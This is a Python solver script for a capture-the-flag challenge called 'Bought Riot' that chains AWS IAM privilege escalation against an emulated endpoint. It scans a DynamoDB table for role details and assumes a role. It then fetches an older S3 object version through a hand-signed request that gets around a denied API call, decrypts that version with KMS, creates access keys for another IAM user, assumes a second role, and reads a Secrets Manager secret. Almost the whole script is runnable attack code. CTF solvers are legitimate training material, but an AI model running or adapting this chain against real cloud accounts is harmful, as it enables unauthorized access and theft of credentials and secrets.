#!/usr/bin/env python3
"""
All-in-one solver for "Bought Riot" / Eastreach supply-road AWS IAM privesc chain.

Usage:
    python3 -m pip install boto3 requests
    python3 solve_bought_riot.py --host 154.57.164.75 --ports 32730,30202

Expected output:
    [+] FLAG: MPTC{...}
"""

import argparse
import json
import sys
import time
import xml.etree.ElementTree as ET

try:
    import requests
    import boto3
    import botocore.awsrequest
    import botocore.auth
    import botocore.credentials
    from botocore.client import Config
except ModuleNotFoundError as e:
    missing = str(e).split("'")[1] if "'" in str(e) else str(e)
    print(f"[!] Missing Python module: {missing}")
    print("[*] Install dependencies with:")
    print("    python3 -m pip install boto3 requests")
    sys.exit(1)


TABLE_NAME = "supply-road-settlements"
REGION = "us-east-1"
S3_CONFIG = Config(s3={"addressing_style": "path"})


def log(msg):
    print(f"[*] {msg}")


def fail(msg):
    print(f"[!] {msg}")
    sys.exit(1)


def retry(fn, attempts=6, delay=1.5, label="operation"):
    last = None
    for i in range(attempts):
        try:
            return fn()
        except Exception as e:
            last = e
            log(f"retry {label} ({i + 1}/{attempts}): {e}")
            time.sleep(delay)
    raise last


def parse_ports(value):
    ports = []
    for part in value.replace(" ", "").split(","):
        if not part:
            continue
        try:
            ports.append(int(part))
        except ValueError:
            fail(f"Invalid port: {part}")
    if len(ports) != 2:
        fail("Provide exactly two ports, for example: --ports 32730,30202")
    return ports


def find_ports(host, candidate_ports):
    """
    Detect which port serves /player-creds.json.
    That port is the briefing/browser port.
    The other port is the AWS-compatible API endpoint.
    """
    for port in candidate_ports:
        url = f"http://{host}:{port}/player-creds.json"
        try:
            r = requests.get(url, timeout=6)
            if r.ok and "access_key_id" in r.text:
                other = [p for p in candidate_ports if p != port][0]
                return port, other, r.json()
        except requests.RequestException:
            pass

    fail(
        "Could not find /player-creds.json on either port. "
        "Check the host, ports, VPN, and challenge instance."
    )


def client(service, ak, sk, token=None, endpoint=None, extra_config=None):
    return boto3.client(
        service,
        aws_access_key_id=ak,
        aws_secret_access_key=sk,
        aws_session_token=token,
        region_name=REGION,
        endpoint_url=endpoint,
        config=extra_config,
    )


def raw_sigv4_get(base_url, params, ak, sk, token, service="s3"):
    """
    Raw signed SigV4 GET for S3 ?versions.

    The SDK's ListObjectVersions is denied, but the raw ?versions subresource
    works in this challenge.
    """
    creds = botocore.credentials.Credentials(ak, sk, token)
    req = botocore.awsrequest.AWSRequest(
        method="GET",
        url=base_url,
        params=params,
    )
    botocore.auth.SigV4Auth(creds, service, REGION).add_auth(req)
    prepared = req.prepare()
    return requests.get(
        prepared.url,
        headers=dict(prepared.headers),
        timeout=10,
    )


def full_scan(ddb, table_name):
    items = []
    kwargs = {}

    while True:
        resp = ddb.scan(TableName=table_name, **kwargs)
        items.extend(resp.get("Items", []))

        if "LastEvaluatedKey" not in resp:
            return items

        kwargs["ExclusiveStartKey"] = resp["LastEvaluatedKey"]


def unwrap_dynamodb_item(item):
    out = {}
    for key, value in item.items():
        if "S" in value:
            out[key] = value["S"]
        elif "N" in value:
            out[key] = value["N"]
        elif "BOOL" in value:
            out[key] = value["BOOL"]
        else:
            out[key] = value
    return out


def parse_versions(xml_text):
    root = ET.fromstring(xml_text)
    namespace = root.tag.split("}")[0] + "}" if root.tag.startswith("{") else ""

    versions = []
    for version in root.findall(f".//{namespace}Version"):
        versions.append(
            {
                "version_id": version.findtext(f"{namespace}VersionId"),
                "is_latest": version.findtext(f"{namespace}IsLatest") == "true",
                "size": int(version.findtext(f"{namespace}Size") or 0),
                "last_modified": version.findtext(f"{namespace}LastModified"),
            }
        )

    return versions


def main():
    parser = argparse.ArgumentParser(
        description="All-in-one solver for Bought Riot"
    )
    parser.add_argument(
        "--host",
        default="154.57.164.75",
        help="Challenge host/IP",
    )
    parser.add_argument(
        "--ports",
        default="32730,30202",
        help="Two challenge ports, comma-separated",
    )
    args = parser.parse_args()

    host = args.host
    candidate_ports = parse_ports(args.ports)

    briefing_port, api_port, creds = find_ports(host, candidate_ports)
    api_endpoint = f"http://{host}:{api_port}"

    log(f"briefing/browser port: {briefing_port}")
    log(f"AWS-compatible API port: {api_port}")
    log(f"API endpoint: {api_endpoint}")

    base_ak = creds.get("access_key_id")
    base_sk = creds.get("secret_access_key")

    if not base_ak or not base_sk:
        print(json.dumps(creds, indent=2))
        fail("player-creds.json missing access_key_id or secret_access_key")

    if "user" in creds:
        log(f"player user: {creds['user']}")

    log("scanning DynamoDB settlements table for LIVE row...")
    ddb = client("dynamodb", base_ak, base_sk, endpoint=api_endpoint)

    raw_items = full_scan(ddb, TABLE_NAME)
    items = [unwrap_dynamodb_item(item) for item in raw_items]
    live_rows = [item for item in items if item.get("status") == "LIVE"]

    if not live_rows:
        print(json.dumps(items[:10], indent=2))
        fail(f"No LIVE row found in {TABLE_NAME}. Inspect schema above.")

    if len(live_rows) > 1:
        log(f"warning: found {len(live_rows)} LIVE rows; using the first")

    live = live_rows[0]
    log("LIVE row:")
    print(json.dumps(live, indent=2))

    required_fields = [
        "scanner_role_arn",
        "scanner_external_id",
        "manifest_bucket",
        "settlement_id",
        "runner_external_id",
    ]
    for field in required_fields:
        if field not in live:
            fail(f"LIVE row missing required field: {field}")

    scanner_role_arn = live["scanner_role_arn"]
    scanner_external_id = live["scanner_external_id"]
    manifest_bucket = live["manifest_bucket"]
    settlement_id = live["settlement_id"]
    runner_external_id = live["runner_external_id"]

    log("assuming supply-road-scanner role...")
    sts = client("sts", base_ak, base_sk, endpoint=api_endpoint)
    scanner_creds = sts.assume_role(
        RoleArn=scanner_role_arn,
        RoleSessionName="scanner-session",
        ExternalId=scanner_external_id,
    )["Credentials"]

    scanner_ak = scanner_creds["AccessKeyId"]
    scanner_sk = scanner_creds["SecretAccessKey"]
    scanner_token = scanner_creds["SessionToken"]

    s3 = client(
        "s3",
        scanner_ak,
        scanner_sk,
        scanner_token,
        endpoint=api_endpoint,
        extra_config=S3_CONFIG,
    )

    manifest_key = f"manifests/{settlement_id}.json"

    log(f"reading current redacted manifest: s3://{manifest_bucket}/{manifest_key}")
    redacted_manifest = retry(
        lambda: json.loads(
            s3.get_object(
                Bucket=manifest_bucket,
                Key=manifest_key,
            )["Body"].read()
        ),
        label="s3:GetObject current manifest",
    )
    print(json.dumps(redacted_manifest, indent=2))

    log("listing previous object versions using raw signed S3 ?versions request...")
    versions_url = f"{api_endpoint}/{manifest_bucket}"
    versions_response = retry(
        lambda: raw_sigv4_get(
            versions_url,
            {"versions": "", "prefix": manifest_key},
            scanner_ak,
            scanner_sk,
            scanner_token,
        ),
        label="raw S3 ?versions",
    )

    if versions_response.status_code >= 400:
        print(versions_response.text)
        fail(f"S3 ?versions failed with HTTP {versions_response.status_code}")

    versions = parse_versions(versions_response.text)
    non_latest_versions = [version for version in versions if not version["is_latest"]]

    if not non_latest_versions:
        print(versions_response.text)
        fail("No previous manifest version found")

    previous_version = max(non_latest_versions, key=lambda version: version["size"])
    previous_version_id = previous_version["version_id"]

    log(
        f"selected previous version: {previous_version_id} "
        f"({previous_version['size']} bytes)"
    )

    log("downloading encrypted previous manifest version...")
    encrypted_previous_manifest = retry(
        lambda: s3.get_object(
            Bucket=manifest_bucket,
            Key=manifest_key,
            VersionId=previous_version_id,
        )["Body"].read(),
        label="s3:GetObjectVersion previous manifest",
    )

    log("decrypting previous manifest with KMS...")
    kms = client(
        "kms",
        scanner_ak,
        scanner_sk,
        scanner_token,
        endpoint=api_endpoint,
    )
    plaintext_manifest = kms.decrypt(
        CiphertextBlob=encrypted_previous_manifest,
    )["Plaintext"]

    unredacted_manifest = json.loads(plaintext_manifest)
    log("unredacted manifest:")
    print(json.dumps(unredacted_manifest, indent=2))

    for field in ["broker_user", "runner_role_arn", "payout_secret_name"]:
        if field not in unredacted_manifest:
            fail(f"unredacted manifest missing required field: {field}")

    broker_user = unredacted_manifest["broker_user"]
    runner_role_arn = unredacted_manifest["runner_role_arn"]
    payout_secret_name = unredacted_manifest["payout_secret_name"]

    log(f"creating access key for broker user: {broker_user}")
    iam = client(
        "iam",
        scanner_ak,
        scanner_sk,
        scanner_token,
        endpoint=api_endpoint,
    )
    new_key = iam.create_access_key(UserName=broker_user)["AccessKey"]

    broker_ak = new_key["AccessKeyId"]
    broker_sk = new_key["SecretAccessKey"]

    log("assuming runner role with broker user's minted keys...")
    broker_sts = client("sts", broker_ak, broker_sk, endpoint=api_endpoint)
    runner_creds = broker_sts.assume_role(
        RoleArn=runner_role_arn,
        RoleSessionName="road-messenger",
        ExternalId=runner_external_id,
    )["Credentials"]

    runner_ak = runner_creds["AccessKeyId"]
    runner_sk = runner_creds["SecretAccessKey"]
    runner_token = runner_creds["SessionToken"]

    log(f"retrieving payout secret: {payout_secret_name}")
    secretsmanager = client(
        "secretsmanager",
        runner_ak,
        runner_sk,
        runner_token,
        endpoint=api_endpoint,
    )
    secret_value = secretsmanager.get_secret_value(SecretId=payout_secret_name)

    flag = secret_value.get("SecretString")
    if not flag and "SecretBinary" in secret_value:
        flag = secret_value["SecretBinary"]

    if not flag:
        print(json.dumps(secret_value, indent=2, default=str))
        fail("Secret did not contain SecretString or SecretBinary")

    print()
    print("=" * 60)
    print(f"[+] FLAG: {flag}")
    print("=" * 60)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Interrupted")
        sys.exit(130)
    except Exception as e:
        print(f"\n[!] Unhandled error: {e}")
        raise
